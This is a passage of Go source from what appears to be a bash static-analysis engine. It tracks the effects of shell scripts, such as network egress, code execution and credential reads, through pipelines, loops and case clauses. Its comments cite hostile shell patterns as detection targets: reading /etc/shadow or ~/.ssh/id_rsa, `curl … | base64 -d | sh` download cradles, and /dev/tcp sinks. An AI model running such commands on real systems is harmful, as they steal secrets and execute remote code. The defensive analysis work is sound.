		Kind:       engine.KindCodeExec,
		Target:     target,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      taint,
		Reversible: false,
	}, true
}

func envWriteEffect(name string, taint engine.Taint) engine.Effect {
	return engine.Effect{
		Kind:       engine.KindEnvWrite,
		Target:     engine.ScopeOf(name),
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      taint,
		Reversible: false,
	}
}

func (it *interp) emit(kind engine.EffectKind, target engine.Scope, mode engine.EffectMode, cert engine.Certainty, taint engine.Taint, atom engine.Atom) {
	e := engine.Effect{
		Kind:       kind,
		Target:     target,
		Mode:       mode,
		Certainty:  cert,
		Taint:      taint,
		Reversible: defaultReversible(kind),
	}
	it.effs = append(it.effs, e)
	it.derive(e, atom)
}

// derive records why one effect follows from the given source atoms. It is the
// interpreter's counterpart of the binder's derivations: the shell's intrinsic
// effects (redirections, stdio, sinks, environment writes) each cite a redirect,
// literal or command atom, so that every effect has a concrete justification.
func (it *interp) derive(e engine.Effect, atoms ...engine.Atom) {
	if len(atoms) == 0 {
		return
	}
	it.ders = append(it.ders, engine.Derivation{
		Effect: e,
		Atoms:  atoms,
		Rules:  []string{intrinsicRule(e.Kind)},
	})
}

// intrinsicRule names the rule the shell itself fires for an intrinsic effect
// kind; it mirrors the binder's rule vocabulary so the two read alike.
func intrinsicRule(k engine.EffectKind) string {
	switch k {
	case engine.KindFSRead:
		return "fs.read"
	case engine.KindFSWrite:
		return "fs.write"
	case engine.KindFSMeta:
		return "fs.meta"
	case engine.KindEnvWrite:
		return "env.write"
	case engine.KindNetEgress:
		return "net.egress"
	case engine.KindNetIngress:
		return "net.ingress"
	case engine.KindIPC:
		return "ipc"
	case engine.KindStdio:
		return "stdio"
	case engine.KindCodeExec:
		return "code.exec"
	default:
		return "effect.derive"
	}
}

// sourceLoc converts a frontend position into the core's source location,
// returning nil when the position carries no information.
func sourceLoc(p Pos, file string) *engine.SourceLoc {
	if p.IsZero() && file == "" {
		return nil
	}
	return &engine.SourceLoc{File: file, Line: p.Line, Col: p.Col}
}

// redirectAtom builds the redirect atom a redirection effect cites.
func (it *interp) redirectAtom(p Pos, text string) engine.Atom {
	return engine.Atom{Kind: engine.AtomRedirect, Text: text, Loc: sourceLoc(p, it.prog.File)}
}

// defaultReversible mirrors the core's default reversibility per kind.
func defaultReversible(k engine.EffectKind) bool {
	switch k {
	case engine.KindFSRead, engine.KindEnvRead, engine.KindNetIngress,
		engine.KindNetEgress, engine.KindStdio, engine.KindCredAccess:
		return true
	default:
		return false
	}
}

// ===========================================================================
// Statement execution
// ===========================================================================

func (it *interp) execStmts(ss []*syntax.Stmt) {
	for _, s := range ss {
		if it.ctl != ctlNone {
			// A control-flow signal that no enclosing construct can consume is a
			// no-op in bash (only `exit` is terminal everywhere): reset it and
			// keep executing, so a stray break/continue/return cannot suppress
			// the rest of the statement list.
			switch it.ctl {
			case ctlExit:
				return
			case ctlReturn:
				if it.depth == 0 {
					it.addNote("return outside a function; ignored")
					it.ctl = ctlNone
					break
				}
				return
			default: // ctlBreak, ctlContinue
				if it.loopDepth == 0 {
					it.addNote("loop-control builtin outside a loop; ignored")
					it.ctl = ctlNone
					break
				}
				return
			}
		}
		it.execStmt(s)
	}
}

func (it *interp) execStmt(s *syntax.Stmt) {
	if s == nil {
		return
	}
	it.step()
	// Finding 94: the statement's own effects — including the redirections
	// processed below, which run before the command is bound — are the unit
	// across which credential material is staged (a read of a credential the
	// statement writes into a file) and read back (a read of a file an earlier
	// statement staged). The pass runs at statement end, once every effect of
	// the statement is known, and the egress join is re-run over the whole
	// slice so an upload of a staged file pairs exactly like an upload of the
	// credential itself.
	effStart := len(it.effs)
	defer func() {
		engine.ApplySecretStaging(it.effs[effStart:], it.staged)
		it.taintEgressWithSecret(effStart, engine.TaintBottom())
	}()
	// Reset the exit status so a stale value from an earlier statement can never
	// leak into a condition or an && / || operand of this one. Statements that
	// compute no status (a bare assignment, a declaration, a function
	// definition) leave it unknown, so both branches of a dependent operator are
	// explored — conservative, never a miss.
	it.status, it.statusKnown = 0, false
	// An input redirection contributes the provenance of the file it reads to
	// this statement's standard input; the contribution is scoped to the
	// statement so it cannot leak into a following one.
	savedInTaint, savedInFed := it.stdinTaint, it.stdinFed
	// A here-string/here-document also pins the input's TEXT for the statement
	// (a stdin-operand consumer reads it); it is scoped like the taint.
	savedInText, savedInTextKnown := it.stdin, it.stdinKnown
	// The resolved redirections of this statement feed the command it dispatchs
	// (Command.Redirs); they are scoped the same way, so a nested statement —
	// a command substitution expanding redirects of its own — can never leak
	// into the enclosing command's view.
	savedStmtRedirs, savedCmdRedirs := it.stmtRedirs, it.cmdRedirs
	// Substitution execution and socket-sink bookkeeping are per statement too:
	// a substitution is executed once per statement, and a /dev/tcp sink is
	// tainted at the end of the statement that opened it.
	savedDone, savedEgress := it.substDone, it.pendingEgress
	savedPersist := it.persistFD
	defer func() {
		it.stdinTaint, it.stdinFed = savedInTaint, savedInFed
		it.stdin, it.stdinKnown = savedInText, savedInTextKnown
		it.stmtRedirs, it.cmdRedirs = savedStmtRedirs, savedCmdRedirs
		it.substDone, it.pendingEgress = savedDone, savedEgress
		it.persistFD = savedPersist
	}()
	it.stmtRedirs = nil
	it.substDone = map[syntax.Node]bool{}
	it.pendingEgress = nil
	// A bare `exec` applies its redirections to the shell itself, so they
	// outlive the statement: the redirection walk below records them
	// (Finding 79).
	it.persistFD = bareExec(s.Cmd)
	// bash performs a simple command's assignments before its redirections, so
	// `F=/etc/shadow read x < $F` reads /etc/shadow: the prefix assignments are
	// bound for the duration of the redirection walk (Finding 114). execCall
	// binds them again for the command itself.
	if restore := it.previewPrefixAssigns(s.Cmd); len(restore) > 0 {
		for _, r := range s.Redirs {
			it.redir(r)
		}
		it.restoreVars(restore)
	} else {
		for _, r := range s.Redirs {
			it.redir(r)
		}
	}
	it.cmdRedirs = it.stmtRedirs
	if s.Cmd == nil {
		return
	}
	if s.Background || s.Coprocess {
		saved := it.state
		savedCtl := it.ctl
		savedResolution := it.saveResolutionScope()
		savedDetached := it.detached
		it.detached = true
		it.state = it.state.Clone()
		// A background job (or coprocess) runs in its own subshell: a
		// control-flow signal it raises must not escape to the enclosing
		// statement list, and the job's resolution state (the hash table and
		// its opaque marker) dies with it.
		it.ctl = ctlNone
		it.scopeDepth++
		it.pushLocalScope()
		it.execCommand(s.Cmd)
		it.detached = savedDetached
		it.popLocalScope()
		it.scopeDepth--
		it.state = saved
		it.ctl = savedCtl
		it.restoreResolutionScope(savedResolution)
		// Launching a job succeeds regardless of the job's own exit status.
		it.status, it.statusKnown = 0, true
		it.applyEgressTaint()
		it.applyPersistentFD(effStart)
		return
	}
	it.execCommand(s.Cmd)
	// The command's output is what a socket redirection of this statement
	// carries; now that the command has been bound, join that provenance onto
	// the sink it fed (Finding 23).
	it.applyEgressTaint()
	// … and onto the descriptors a bare `exec` bound earlier, which this
	// command inherited (Finding 79).
	it.applyPersistentFD(effStart)
	// `! cmd` inverts the command's exit status (bash semantics), which decides
	// the reachable branch of a following if / && / || / while.
	if s.Negated && it.statusKnown {
		if it.status == 0 {
			it.status = 1
		} else {
			it.status = 0
		}
	}
}

func (it *interp) execCommand(c syntax.Command) {
	switch c := c.(type) {
	case nil:
		// bare redirection
	case *syntax.CallExpr:
		it.execCall(c)
	case *syntax.BinaryCmd:
		it.execBinary(c)
	case *syntax.Block:
		it.execStmts(c.Stmts)
	case *syntax.Subshell:
		saved := it.state
		savedCtl := it.ctl
		savedResolution := it.saveResolutionScope()
		it.state = it.state.Clone()
		// A subshell runs in its own shell: a control-flow signal it raises must
		// be confined to it, never abort the enclosing statement list. Its
		// resolution state dies with it too — a PATH or BASH_CMDS plant inside a
		// subshell cannot shadow a later command (dx24/dx25) — so the opaque-
		// resolution flag and the command-hash table are restored together with Σ.
		it.ctl = ctlNone
		it.scopeDepth++
		it.pushLocalScope()
		it.execStmts(c.Stmts)
		it.popLocalScope()
		it.scopeDepth--
		it.state = saved
		it.ctl = savedCtl
		it.restoreResolutionScope(savedResolution)
	case *syntax.IfClause:
		it.execIf(c)
	case *syntax.WhileClause:
		it.execWhile(c)
	case *syntax.ForClause:
		it.execFor(c)
	case *syntax.CaseClause:
		it.execCase(c)
	case *syntax.FuncDecl:
		it.execFuncDecl(c)
	case *syntax.DeclClause:
		it.execDecl(c)
	case *syntax.TimeClause:
		if c.Stmt != nil {
			it.execStmt(c.Stmt)
		}
	case *syntax.CoprocClause:
		saved := it.state
		savedCtl := it.ctl
		savedResolution := it.saveResolutionScope()
		savedDetached := it.detached
		it.detached = true
		it.state = it.state.Clone()
		it.ctl = ctlNone
		it.scopeDepth++
		// The body's network egress is what a later write into the coprocess's
		// stdin pipe feeds, so its effects are remembered under the coprocess's
		// name (Finding 95).
		effStart := len(it.effs)
		if c.Stmt != nil {
			it.execStmt(c.Stmt)
		}
		coproc := ""
		if v, ok := literalOf(c.Name); ok {
			coproc = v
		}
		it.recordCoproc(coproc, effStart)
		it.detached = savedDetached
		it.state = saved
		it.ctl = savedCtl
		it.scopeDepth--
		it.restoreResolutionScope(savedResolution)
	case *syntax.ArithmCmd:
		// Walk the expression so any command/process substitution inside it is
		// executed (its effects recorded); the command's own status is unknown.
		it.expandSubstsIn(c)
		// A quoted `$(…)` or backtick token inside the expression is literal to
		// the parser, but the shell expands the expression text before
		// evaluating it, so the substitution still runs (verified live: bash
		// executes `$(touch …)` inside $(( … )) even when single-quoted).
		if it.arithmSpanHasSubstText(c) {
			e := it.markTopEffect("command substitution in arithmetic context executes during expansion")
			it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: it.src, Loc: sourceLoc(fromMvdanPos(c.Pos()), it.prog.File)})
		}
		// `((x=$(cmd)))` also assigns the value to x, so the variable carries the
		// substituted data's provenance (Finding 61).
		it.arithmAssignTaint(c.X)
		it.status, it.statusKnown = 0, false
	case *syntax.TestClause:
		// A `[[ … ]]` clause expands each of its words twice — once by
		// expandSubstsIn (to run any command/process substitution) and again by
		// testFileReads (to resolve the file-test operand). Memoise within this
		// clause so each substitution's effects run exactly once.
		substMemo, procMemo := it.substMemo, it.procMemo
		it.substMemo = make(map[*syntax.CmdSubst]substInfo)
		it.procMemo = make(map[*syntax.ProcSubst]bool)
		it.expandSubstsIn(c)
		it.testFileReads(c)
		it.substMemo, it.procMemo = substMemo, procMemo
		it.status, it.statusKnown = 0, false
	case *syntax.LetClause:
		it.expandSubstsIn(c)
		if it.arithmSpanHasSubstText(c) {
			te := it.markTopEffect("command substitution in arithmetic context executes during expansion")
			it.derive(te, engine.Atom{Kind: engine.AtomCommand, Text: it.src, Loc: sourceLoc(fromMvdanPos(c.Pos()), it.prog.File)})
		}
		for _, e := range c.Exprs {
			it.arithmAssignTaint(e)
		}
		it.status, it.statusKnown = 0, false
	default:
		// An unhandled construct must not silently drop its effects: record a ⊤
		// effect and a note rather than only a note.
		e := it.markTopEffect("unsupported construct at " + fromMvdanPos(c.Pos()).String())
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: it.src, Loc: sourceLoc(fromMvdanPos(c.Pos()), it.prog.File)})
		it.status, it.statusKnown = 0, false
	}
}

// testFileReads reports the filesystem read implied by a file-test operator in a
// `[[ … ]]` conditional ([[ -f /etc/passwd ]]), which the generic expansion does
// not model.
func (it *interp) testFileReads(c *syntax.TestClause) {
	if c == nil || c.X == nil {
		return
	}
	syntax.Walk(c.X, func(n syntax.Node) bool {
		ut, ok := n.(*syntax.UnaryTest)
		if !ok {
			return true
		}
		w, ok := ut.X.(*syntax.Word)
		if !ok {
			return true
		}
		switch ut.Op.String() {
		case "-e", "-f", "-d", "-r", "-w", "-x", "-s", "-L", "-h", "-b", "-c", "-p", "-S", "-g", "-u", "-k", "-N":
			val, known, taint := it.expandLiteral(w)
			if !known {
				// Same numeric-class confinement as a redirection: a file test
				// on out-$?.log reads within the literal directory, not ⊤.
				target := engine.ScopeTop()
				if dir, ok := it.numericConfinedDir(w); ok {
					target = engine.ScopeOf(dir)
				}
				it.emit(engine.KindFSRead, target, engine.ModeDirect, engine.CertaintyCertain, taint, it.redirectAtom(fromMvdanPos(w.Pos()), "-test"))
				return true
			}
			if val != "" {
				it.emit(engine.KindFSRead, engine.ScopeOf(val), engine.ModeDirect, engine.CertaintyCertain, taint, it.redirectAtom(fromMvdanPos(w.Pos()), "-test"))
			}
		}
		return true
	})
}

// ===========================================================================
// Pipelines and AND/OR lists
// ===========================================================================

func (it *interp) execBinary(b *syntax.BinaryCmd) {
	switch b.Op {
	case syntax.Pipe, syntax.PipeAll:
		it.execPipeline(b)
	case syntax.AndStmt, syntax.OrStmt:
		it.execAndOr(b)
	}
}

// execPipeline runs every stage of a pipeline in its own subshell copy of Σ,
// threading the (folded) standard output of each stage into the next — this is
// the pipeline's value flow. A stage that is a code-execution sink turns the
// flowing value into executed code, which the sink itself reports as ⊤ when it
// is dispatched.
func (it *interp) execPipeline(b *syntax.BinaryCmd) {
	stages := it.flattenPipeline(b)

	savedIn, savedKnown, savedTaint, savedNet := it.stdin, it.stdinKnown, it.stdinTaint, it.stdinNet
	savedFed := it.stdinFed
	in, inKnown, inTaint, inNet := it.stdin, it.stdinKnown, it.stdinTaint, it.stdinNet
	inFed := it.stdinFed
	for i, st := range stages {
		it.stdin, it.stdinKnown, it.stdinTaint, it.stdinNet = in, inKnown, inTaint, inNet
		// Every stage after the first is fed by its predecessor's output, so a
		// command language arriving through a pipe is a real stdin feed
		// (Finding 60).
		it.stdinFed = inFed || i > 0
		savedState := it.state
		savedCtl := it.ctl
		// With `shopt -s lastpipe` the last stage of a (multi-stage) pipeline
		// runs in the current shell, not a subshell, so its assignments
		// (mapfile/read) persist after the pipeline (Finding 122). Every other
		// stage keeps its own copy of Σ and the enclosing state is restored.
		lastInShell := it.state.Lastpipe && len(stages) > 1 && i == len(stages)-1
		savedResolution := it.saveResolutionScope()
		if !lastInShell {
			it.state = it.state.Clone()
			// A non-last stage's resolution state dies with the stage: a PATH
			// plant inside it cannot shadow a later command (dx24/dx25). With
			// `shopt -s lastpipe` the last stage runs in the current shell, so
			// its plants persist (Finding 122).
			it.scopeDepth++
			it.pushLocalScope()
		}
		// Each pipeline stage runs in its own subshell; confine any control-flow
		// signal it raises so it cannot abort the enclosing statement list.
		it.ctl = ctlNone
		it.stdout, it.stdoutKnown, it.stdoutTaint = "", false, engine.TaintBottom()
		effStart := len(it.effs)
		it.execStmt(st)
		out, ok, outTaint := it.stdout, it.stdoutKnown, it.stdoutTaint
		if !lastInShell {
			it.popLocalScope()
			it.state = savedState
			it.scopeDepth--
			it.restoreResolutionScope(savedResolution)
		}
		it.ctl = savedCtl
		in, inKnown, inTaint = out, ok, outTaint
		// The value flowing to the next stage came from a network egress when
		// this stage — or any earlier one of the pipeline — contributed a
		// NetEgress effect: the downstream sink is then fed by network content
		// (the download-cradle flow). It is OR-ed rather than assigned, so a
		// stage that adds no egress of its own but only passes the bytes on
		// (tee, cat, tr, grep, base64 -d, …) cannot reset a flow already
		// established upstream: `curl … | base64 -d | sh` is a cradle too.
		inNet = inNet || stageHasNetEgress(it.effs[effStart:])
	}
	it.stdin, it.stdinKnown, it.stdinTaint, it.stdinNet = savedIn, savedKnown, savedTaint, savedNet
	it.stdinFed = savedFed
	it.status, it.statusKnown = 0, false
}

// stageHasNetEgress reports whether a pipeline stage contributed a NetEgress
// effect, so the value it folds to the next stage is network content.
func stageHasNetEgress(effs []engine.Effect) bool {
	for _, e := range effs {
		if e.Kind == engine.KindNetEgress {
			return true
		}
	}
	return false
}

func (it *interp) flattenPipeline(b *syntax.BinaryCmd) []*syntax.Stmt {
	var out []*syntax.Stmt
	var walk func(x *syntax.Stmt)
	walk = func(x *syntax.Stmt) {
		if x == nil {
			return
		}
		if bc, ok := x.Cmd.(*syntax.BinaryCmd); ok && (bc.Op == syntax.Pipe || bc.Op == syntax.PipeAll) {
			walk(bc.X)
			walk(bc.Y)
			return
		}
		out = append(out, x)
	}
	walk(b.X)
	walk(b.Y)
	return out
}

// execAndOr runs the right-hand side only when the left-hand side's exit status
// makes it reachable; an unknown status conservatively runs it.
func (it *interp) execAndOr(b *syntax.BinaryCmd) {
	it.execStmt(b.X)
	val, known := it.status, it.statusKnown
	run := true
	if known {
		if b.Op == syntax.AndStmt {
			run = val == 0
		} else {
			run = val != 0
		}
	}
	if run {
		wasFailure := it.failureBranch
		if b.Op == syntax.OrStmt {
			it.failureBranch = true
		}
		if !known {
			// The RHS is executed only speculatively (the LHS status is
			// unknown): a terminal control-flow signal it raises must not escape
			// and abort the enclosing statement list.
			savedCtl := it.ctl
			it.ctl = ctlNone
			it.execStmt(b.Y)
			it.ctl = savedCtl
			it.statusKnown = false
			it.failureBranch = wasFailure
			return
		}
		it.execStmt(b.Y)
		it.failureBranch = wasFailure
	}
}

// ===========================================================================
// Control flow
// ===========================================================================

func (it *interp) execIf(c *syntax.IfClause) {
	it.execStmts(c.Cond)
	val, known := it.status, it.statusKnown
	if known {
		switch {
		case val == 0:
			if len(c.Then) == 0 {
				it.status, it.statusKnown = 0, true
			} else {
				it.execStmts(c.Then)
			}
		case c.Else == nil || (len(c.Else.Cond) == 0 && len(c.Else.Then) == 0):
			// No branch taken: an `if` that runs nothing exits 0.
			it.status, it.statusKnown = 0, true
		default:
			it.execElse(c.Else)
		}
		return
	}
	// Undecidable condition: execute both branches and join both the effects
	// (already accumulated) and the two resulting states. A control-flow signal
	// raised inside a speculatively executed branch must not escape it.
	savedCtl := it.ctl
	it.ctl = ctlNone
	base := it.state.Clone()
	it.execStmts(c.Then)
	a := it.state
	it.state = base
	it.ctl = ctlNone
	it.execElse(c.Else)
	b := it.state
	it.state = joinStates(a, b)
	it.ctl = savedCtl
	it.status, it.statusKnown = 0, false
}

func (it *interp) execElse(e *syntax.IfClause) {
	if e == nil {
		return
	}
	if len(e.Cond) > 0 { // elif
		it.execIf(e)
		return
	}
	it.execStmts(e.Then)
}

func (it *interp) execWhile(c *syntax.WhileClause) {
	it.loopDepth++
	defer func() { it.loopDepth-- }()
	ran := false
	for {
		it.step()
		it.execStmts(c.Cond)
		val, known := it.status, it.statusKnown
		ok := val == 0
		if c.Until {
			ok = !ok
		}
		if !known {
			it.execStmts(c.Do)
			it.markTop("loop condition is not statically decidable")
			it.handleLoopCtl()
			return
		}
		if !ok {
			if !ran {
				// The loop never ran: its exit status is 0.
				it.status, it.statusKnown = 0, true
			} else {
				it.statusKnown = false
			}
			return
		}
		ran = true
		it.execStmts(c.Do)
		if it.handleLoopCtl() {
			return
		}
	}
}

// wordHasAssignExpansion reports whether a word contains a parameter expansion
// that assigns to its variable (`${w:=word}`/`${w=word}`), whose output the
// analysis collapses to an empty field.
func wordHasAssignExpansion(w *syntax.Word) bool {
	if w == nil {
		return false
	}
	found := false
	var walk func([]syntax.WordPart)
	walk = func(parts []syntax.WordPart) {
		for _, p := range parts {
			switch pp := p.(type) {
			case *syntax.ParamExp:
				if pp.Exp != nil && (pp.Exp.Op == syntax.AssignUnset || pp.Exp.Op == syntax.AssignUnsetOrNull) {
					found = true
				}
				if pp.Exp != nil && pp.Exp.Word != nil {
					walk(pp.Exp.Word.Parts)
				}
			case *syntax.DblQuoted:
				walk(pp.Parts)
			}
		}
	}
	walk(w.Parts)
	return found
}

func (it *interp) execFor(c *syntax.ForClause) {
	it.loopDepth++
	defer func() { it.loopDepth-- }()
	switch loop := c.Loop.(type) {
	case *syntax.WordIter:
		name := ""
		if loop.Name != nil {
			name = loop.Name.Value
		}
		// A nameref loop variable assigns through to its pointee (bash: all
		// assignments to a nameref are performed on the referenced variable), so
		// `declare -n r=PATH; for r in .; do :; done` really writes PATH. Every
		// item the loop binds therefore plants the PATH/BASH_CMDS resolution
		// shadow exactly like a plain assignment does (no-silent-miss).
		if name != "" {
			name = it.assignTarget(name)
		}
		loopPos := fromMvdanPos(c.Pos())
		bindLoopVar := func(v string, known, assumed bool) {
			if name == "" {
				return
			}
			if known {
				it.state.SetKnown(name, v, engine.TaintBottom())
			} else {
				it.state.SetUnknown(name, engine.TaintBottom())
			}
			it.state.markAssumed(name, assumed)
			it.resolutionAssign(name, false, false, known, v)
			it.pathPlantShadow(name, known, v, false, loopPos)
		}
		if !loop.InPos.IsValid() && len(loop.Items) == 0 {
			bindLoopVar("", false, false)
			it.execStmts(c.Do)
			it.markTop("for-loop over positional parameters")
			it.handleLoopCtl()
			return
		}
		var vals []string
		known := true
		assumed := false
		for _, w := range loop.Items {
			assumed = assumed || it.wordAssumed(w)
			ew := it.expandFields(w)
			if !ew.known || wordHasAssignExpansion(w) {
				// `${w:=$(cat ~/.ssh/id_rsa)}` assigns the substitution's
				// stdout to w; the analysis collapses that output to "", so the
				// item list would be empty and the loop body would never be
				// analysed. Treat the item as unknown so the body runs and the
				// substitution's reads are reported (Finding 38).
				known = false
			}
			vals = append(vals, ew.fields...)
		}
		if !known {
			bindLoopVar("", false, false)
			it.execStmts(c.Do)
			it.markTop("for-loop over a dynamically-known word list")
			it.handleLoopCtl()
			return
		}
		for _, v := range vals {
			it.step()
			bindLoopVar(v, true, assumed)
			it.execStmts(c.Do)
			if it.handleLoopCtl() {
				return
			}
		}
		if len(vals) == 0 {
			// The loop ran no iterations: its exit status is 0.
			it.status, it.statusKnown = 0, true
		}

	case *syntax.CStyleLoop:
		// Walk the arithmetic clauses so any command/process substitution in the
		// init/cond/post expressions is executed (its effects recorded).
		if loop.Init != nil {
			it.expandSubstsIn(loop.Init)
		}
		if loop.Cond != nil {
			it.expandSubstsIn(loop.Cond)
		}
		if loop.Post != nil {
			it.expandSubstsIn(loop.Post)
		}
		// Without modelling the arithmetic, a C-style loop is treated like a
		// loop with an unknown bound: iterate until the budget stops it.
		for {
			it.step()
			it.execStmts(c.Do)
			if it.handleLoopCtl() {
				return
			}
		}
	}
}

// handleLoopCtl consumes a break/continue issued by a loop body, returning true
// when the loop must stop (break, or an enclosing return/exit).
func (it *interp) handleLoopCtl() (stop bool) {
	switch it.ctl {
	case ctlBreak:
		it.ctl = ctlNone
		return true
	case ctlContinue:
		it.ctl = ctlNone
		return false
	case ctlReturn, ctlExit:
		return true
	}
	return false
}

// shellNoEffectBuiltins are the builtins whose invocation binds no external
// program and reports no effect of its own (their output folds into the
// pipeline value): an arm running only these is a genuine no-op, not a dropped
// parse (dx25).
var shellNoEffectBuiltins = map[string]bool{
	"echo": true, "printf": true, ":": true, "true": true, "false": true,
	"test": true, "[": true, "set": true, "shift": true, "export": true,
	"readonly": true, "declare": true, "typeset": true, "local": true,
	"unset": true, "cd": true, "pwd": true, "alias": true, "unalias": true,
	"hash": true, "read": true, "mapfile": true, "readarray": true,
	"umask": true, "wait": true, "jobs": true, "bg": true, "fg": true,
	"getopts": true, "pushd": true, "popd": true, "dirs": true, "shopt": true,
	"let": true, "exit": true, "return": true, "break": true, "continue": true,
	"trap": true, "fc": true, "history": true, "ulimit": true, "times": true,
	"help": true, "logout": true, "suspend": true, "disown": true,
	"caller": true, "bind": true, "compgen": true, "complete": true,
}

// caseArmsBindExternal reports whether any arm of the case clause invokes a
// non-builtin command, so a clause that bound nothing dropped a real command
// rather than being a genuine builtin-only no-op (dx25). A dynamic head word
// counts as external.
func caseArmsBindExternal(c *syntax.CaseClause) bool {
	found := false
	syntax.Walk(c, func(n syntax.Node) bool {
		if found {
			return true
		}
		call, ok := n.(*syntax.CallExpr)
		if !ok || len(call.Args) == 0 {
			return true
		}
		raw, lit := literalOf(call.Args[0])
		if !lit || !shellNoEffectBuiltins[raw] {
			found = true
		}
		return found
	})
	return found
}

func (it *interp) execCase(c *syntax.CaseClause) {
	caseEffStart := len(it.effs)
	caseCmdStart := len(it.cmds)
	ambiguous := it.execCaseWalk(c)
	// A case clause whose arms invoke external commands but bound no command
	// and no effect — keyword-shaped subjects and patterns the matcher cannot
	// decide — must not read as a no-op: the shell may run any of the arms, so
	// the clause degrades to ⊤ (dx25 keyword-shaped case words). A case whose
	// subject and patterns were decided statically and matched no arm is a
	// genuine no-op in bash and must not degrade.
	if ambiguous && len(it.effs) == caseEffStart && len(it.cmds) == caseCmdStart && caseArmsBindExternal(c) {
		it.markTop("case arms bound nothing: ambiguous parse, assuming ⊤")
	}
}

// execCaseWalk runs the arms of a case clause and reports whether the match
// outcome was ambiguous (an undecidable subject or pattern), in which case the
// caller keeps the conservative ⊤ backstop. A statically decided non-match
// returns false: bash runs nothing.
func (it *interp) execCaseWalk(c *syntax.CaseClause) bool {
	subj := ""
	known := true
	if c.Word != nil {
		subj, known, _ = it.expandLiteral(c.Word)
		known = known && !it.wordAssumed(c.Word) && !wordStartsWithTilde(c.Word)
	}
	if !known {
		for _, item := range c.Items {
			it.execStmts(item.Stmts)
		}
		it.markTop("case subject is not statically decidable")
		return true
	}
	if it.state.NoCaseMatch {
		// `shopt -s nocasematch` makes the pattern match case-insensitively,
		// so the arm that looks unmatched (`foo` vs FOO) is the one bash runs.
		// The analysis has no case-folding pattern engine, so every arm is
		// executed and the report is ⊤ rather than silently dropping the arm
		// bash would take (Finding 36).
		for _, item := range c.Items {
			it.execStmts(item.Stmts)
		}
		it.markTop("case matching is case-insensitive (nocasematch)")
		return true
	}
	defIdx := -1
	for i, item := range c.Items {
		if len(item.Patterns) == 0 {
			if defIdx < 0 {
				defIdx = i
			}
			continue
		}
		matched, unknown := it.caseMatch(subj, item.Patterns)
		if unknown {
			// A pattern that cannot be decided (a dynamic word) might match:
			// run its arm and degrade to ⊤ rather than silently drop it.
			it.execStmts(item.Stmts)
			it.markTop("case pattern is not statically decidable")
			return true
		}
		if !matched {
			continue
		}
		it.execStmts(item.Stmts)
		switch item.Op.String() {
		case ";&":
			// Fall through: run every following arm's body until one ends in
			// ";;" (a ";"-terminated arm does not continue the fall-through).
			for j := i + 1; j < len(c.Items); j++ {
				it.execStmts(c.Items[j].Stmts)
				if c.Items[j].Op.String() != ";&" {
					break
				}
			}
		case ";;&":
			// Resume matching: keep testing the remaining arms.
			for j := i + 1; j < len(c.Items); j++ {
				m2, unk2 := it.caseMatch(subj, c.Items[j].Patterns)
				if unk2 {
					it.execStmts(c.Items[j].Stmts)
					it.markTop("case pattern is not statically decidable")
					return true
				}
				if m2 {
					it.execStmts(c.Items[j].Stmts)
					if c.Items[j].Op.String() != ";;&" {
						break
					}
				}
			}
		}
		return false
	}
	if defIdx >= 0 {
		it.execStmts(c.Items[defIdx].Stmts)
		return false
	}
	// No arm matched and there is no default: the case exits 0. The match was
	// decided statically, so this is the no-op bash performs.
	it.status, it.statusKnown = 0, true
	return false
}

// caseMatch reports whether any of pats matches subj. The second result is true
// when a pattern cannot be decided statically (it must then be treated as
// possibly matching, never as a non-match).
func (it *interp) caseMatch(subj string, pats []*syntax.Word) (matched, unknown bool) {
	for _, p := range pats {
		pat, ok := it.casePattern(p)
		if !ok || it.wordAssumed(p) || wordStartsWithTilde(p) {
			return false, true
		}
		m, ok := globMatch(pat, subj)
		if !ok {
			// The pattern uses a construct the matcher cannot faithfully
			// evaluate: it must be treated as possibly matching, never as a
			// non-match, so the arm is not silently dropped.
			return false, true
		}
		if m {
			return true, false
		}
	}
	return false, false
}

// casePattern expands a case pattern word to the pattern text globMatch
// evaluates. A pattern word is "known" even when it contains shell glob syntax
// (a legitimate part of a case pattern), so only a genuinely dynamic word
// yields ok=false.
//
// The expansion follows bash's rule for a pattern word: text produced by a
// quoted part is literal (its metacharacters are quoted), text produced by an
// unquoted part keeps its glob syntax. `'[a-z]'` therefore matches the six
// characters and `"*"` a literal asterisk (Finding 37), while a mixed word such
// as `[a-z]""` or `"$d"/*` is a class or a star with a literal part — never a
// wholesale-escaped string that matches nothing, which would turn a decided
// match into a silent drop of the arm (no-silent-miss).
func (it *interp) casePattern(p *syntax.Word) (string, bool) {
	if p == nil {
		return "", true
	}
	if !it.patternKnown(p) {
		return "", false
	}
	var out string
	bad := false
	func() {
		defer func() {
			if r := recover(); r != nil {
				if _, isBudget := r.(budgetError); isBudget {
					panic(r)
				}
				bad = true
			}
		}()
		s, err := expand.Pattern(it.newCfg(), p)
		if err != nil {
			bad = true
			return
		}
		out = s
	}()
	if bad {
		return "", false
	}
	return out, true
}

// wordStartsWithTilde reports whether w's leading unquoted text is a tilde.
// A leading `~` is expanded by the shell against the host: `~`/`~/` read the
// assumed $HOME and `~user` reads the user database, so the expansion is a
// host-assumed value that must never decide a case match (no-silent-miss). A
// quoted tilde is literal and stays decidable.
func wordStartsWithTilde(w *syntax.Word) bool {
	if w == nil || len(w.Parts) == 0 {
		return false
	}
	lit, ok := w.Parts[0].(*syntax.Lit)
	return ok && strings.HasPrefix(lit.Value, "~")
}

// patternKnown reports whether a case-pattern word's text is statically
// determinable; unlike wordKnown, unquoted glob metacharacters are treated as
// known pattern syntax rather than as unknown content.
func (it *interp) patternKnown(w *syntax.Word) bool {
	if w == nil {
		return true
	}
	for _, p := range w.Parts {
		if !it.patternPartKnown(p) {
			return false
		}
	}
	return true
}

func (it *interp) patternPartKnown(p syntax.WordPart) bool {
	switch p := p.(type) {
	case *syntax.Lit:
		return true
	case *syntax.SglQuoted:
		return true
	case *syntax.DblQuoted:
		for _, ip := range p.Parts {
			if !it.partKnown(ip, true) {
				return false
			}
		}
		return true
	case *syntax.ExtGlob:
		return true
	default:
		return it.partKnown(p, false)
	}
}

func (it *interp) execFuncDecl(c *syntax.FuncDecl) {
	if c.Name == nil {
		return
	}
	name := c.Name.Value
	it.funcRaw[name] = c
	if it.state.Funcs == nil {
		it.state.Funcs = map[string]*Func{}
	}
	it.state.Funcs[name] = &Func{Pos: fromMvdanPos(c.Name.Pos()), Name: name}
}

// declHasGlobalFlag reports whether a declaration's arguments carry the
